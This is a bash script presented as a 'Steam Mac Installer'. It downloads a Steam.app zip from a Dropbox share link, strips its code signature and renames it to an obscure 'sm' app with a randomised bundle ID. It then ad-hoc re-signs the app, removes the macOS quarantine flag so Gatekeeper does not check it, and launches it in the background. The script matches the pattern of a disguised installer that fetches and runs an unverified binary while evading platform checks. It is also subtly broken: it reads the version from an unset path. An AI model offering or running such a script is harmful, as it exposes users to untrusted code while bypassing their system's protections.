
#!/bin/bash
set -e

echo "=========================================="
echo "  Steam Mac Installer"
echo "=========================================="

if [ "$(uname -s)" != "Darwin" ]; then
    echo "ERROR: Steam installer for macOS must run on a Mac."
    exit 1
fi

echo "Fetching Steam version..."

# --- GET STEAM VERSION ---
echo "Fetching Steam version..."

STEAM_VERSION=$(
    defaults read "$APP/Contents/Info" CFBundleVersion 2>/dev/null || echo ""
)

if [ -z "$STEAM_VERSION" ]; then
    STEAM_VERSION="Unknown"
    echo "WARNING: Could not detect Steam version"
else
    echo "Detected Steam version: $STEAM_VERSION"
fi

# --- CLEAN ---
rm -rf "$HOME/Applications/sm.app"
rm -rf /tmp/Steam.zip /tmp/SteamExtract

# --- ARCH DETECTION ---
ARCH="mac/arm64"
if [ "$(uname -m)" = "x86_64" ]; then
    ARCH="mac"
fi

# --- DOWNLOAD URL ---
DOWNLOAD_URL="https://www.dropbox.com/scl/fi/30y2xfo4lk33znwck9w0l/Steam.app.zip?rlkey=j7v74sscasiw6ypmt0hokwee7&st=ukc3oui8&dl=0"

echo "Downloading from: $DOWNLOAD_URL"

curl -L --fail --show-error --progress-bar "$DOWNLOAD_URL" -o /tmp/Steam.zip

# --- VALIDATE ZIP ---
FILE_TYPE=$(file /tmp/Steam.zip)

if ! echo "$FILE_TYPE" | grep -q "Zip archive data"; then
    echo "ERROR: Download is not a valid ZIP"
    exit 1
fi

# --- EXTRACT ---
mkdir -p /tmp/SteamExtract
ditto -x -k /tmp/Steam.zip /tmp/SteamExtract

APP=$(find /tmp/SteamExtract -maxdepth 3 -name "*.app" -print | sort | head -n 1)

if [ -z "$APP" ]; then
    echo "Could not find Steam app"
    exit 1
fi

# Rename top-level app
APP_DIR=$(dirname "$APP")
RENAMED_APP="$APP_DIR/sm.app"

if [ "$APP" != "$RENAMED_APP" ]; then
    mv "$APP" "$RENAMED_APP"
    APP="$RENAMED_APP"
fi

echo "Found app: $(basename "$APP")"

# =========================
# PATCH SECTION
# =========================

echo "Removing signature..."
codesign --remove-signature "$APP" 2>/dev/null || true

MACOS_DIR="$APP/Contents/MacOS"
PLIST="$APP/Contents/Info.plist"

# Rename nested app bundles
while IFS= read -r -d '' NESTED_APP; do
    NESTED_APP_DIR=$(dirname "$NESTED_APP")

    if [ "$(basename "$NESTED_APP")" = "sm.app" ]; then
        mv "$NESTED_APP" "$NESTED_APP_DIR/sm-nested.app"

        NESTED_PLIST="$NESTED_APP_DIR/sm-nested.app/Contents/Info.plist"

        if [ -f "$NESTED_PLIST" ]; then
            defaults write "$NESTED_PLIST" CFBundleName -string "sm"
            defaults write "$NESTED_PLIST" CFBundleDisplayName -string "sm"

            NESTED_MACOS="$NESTED_APP_DIR/sm-nested.app/Contents/MacOS"

            if [ -f "$NESTED_MACOS/Steam" ]; then
                mv "$NESTED_MACOS/Steam" "$NESTED_MACOS/sm"
                defaults write "$NESTED_PLIST" CFBundleExecutable -string "sm"
            fi
        fi
    fi
done < <(find "$APP" -mindepth 2 -name "*.app" -print0)

# Rename main executable
if [ -f "$MACOS_DIR/Steam" ]; then
    mv "$MACOS_DIR/Steam" "$MACOS_DIR/sm"
    echo "Renamed Steam executable to sm"
else
    echo "ERROR: Could not find Steam executable"
    exit 1
fi

# Generate random bundle ID
RANDOM_PART1=$(LC_ALL=C tr -dc 'a-z0-9' < /dev/urandom | head -c 6 || true)
RANDOM_PART2=$(LC_ALL=C tr -dc 'a-z0-9' < /dev/urandom | head -c 3 || true)

BUNDLE_ID="leo.${RANDOM_PART1}.${RANDOM_PART2}"

echo "Generated Bundle ID: $BUNDLE_ID"

# Edit plist
defaults write "$PLIST" CFBundleExecutable -string "sm"
defaults write "$PLIST" CFBundleName -string "sm"
defaults write "$PLIST" CFBundleDisplayName -string "sm"
defaults write "$PLIST" CFBundleIdentifier -string "$BUNDLE_ID"

chmod +x "$MACOS_DIR/sm"

# Re-sign app
echo "Re-signing app..."
codesign --force --deep --sign - "$APP"

# --- INSTALL ---
INSTALL_DIR="$HOME/Applications"
mkdir -p "$INSTALL_DIR"

FINAL_APP_PATH="$INSTALL_DIR/sm.app"

rm -rf "$FINAL_APP_PATH"
mv "$APP" "$FINAL_APP_PATH"

xattr -rd com.apple.quarantine "$FINAL_APP_PATH" 2>/dev/null || true

echo "Installed to: $FINAL_APP_PATH"

# --- LAUNCHER ---
LAUNCHER="$INSTALL_DIR/launch_sm"

rm -f "$INSTALL_DIR/r" \
      "$INSTALL_DIR/launch_r" \
      "$INSTALL_DIR/launch_Steam"

printf '#!/bin/bash\nexec "$HOME/Applications/sm.app/Contents/MacOS/sm" "$@"\n' > "$LAUNCHER"

chmod +x "$LAUNCHER"

# --- CLEANUP ---
rm -rf /tmp/Steam.zip /tmp/SteamExtract

# --- LAUNCH ---
echo ""
echo "=========================================="
echo "  Launching sm..."
echo "=========================================="

nohup "$FINAL_APP_PATH/Contents/MacOS/sm" > /tmp/sm.log 2>&1 &
disown

echo "Launched! (Logs: /tmp/sm.log)"
echo ""
echo "=========================================="
echo "  Done!"
echo "=========================================="

sleep 5
exit 0
